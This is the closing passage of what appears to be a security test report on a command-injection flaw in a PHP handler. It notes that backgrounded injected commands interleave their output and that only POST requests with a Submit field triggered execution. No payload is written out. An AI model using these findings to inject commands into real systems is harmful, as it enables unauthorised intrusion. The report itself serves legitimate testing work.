6. **Output ordering.** Background execution (`&`) can interleave stdout from concurrent processes; the raw block is provided rather than a cleaned-up summary.
7. **GET behaviour.** Although the source reads `$_REQUEST['ip']`, the handler requires `$_POST['Submit']`; GET-only requests were tested and did not execute commands.

---

**End of report**
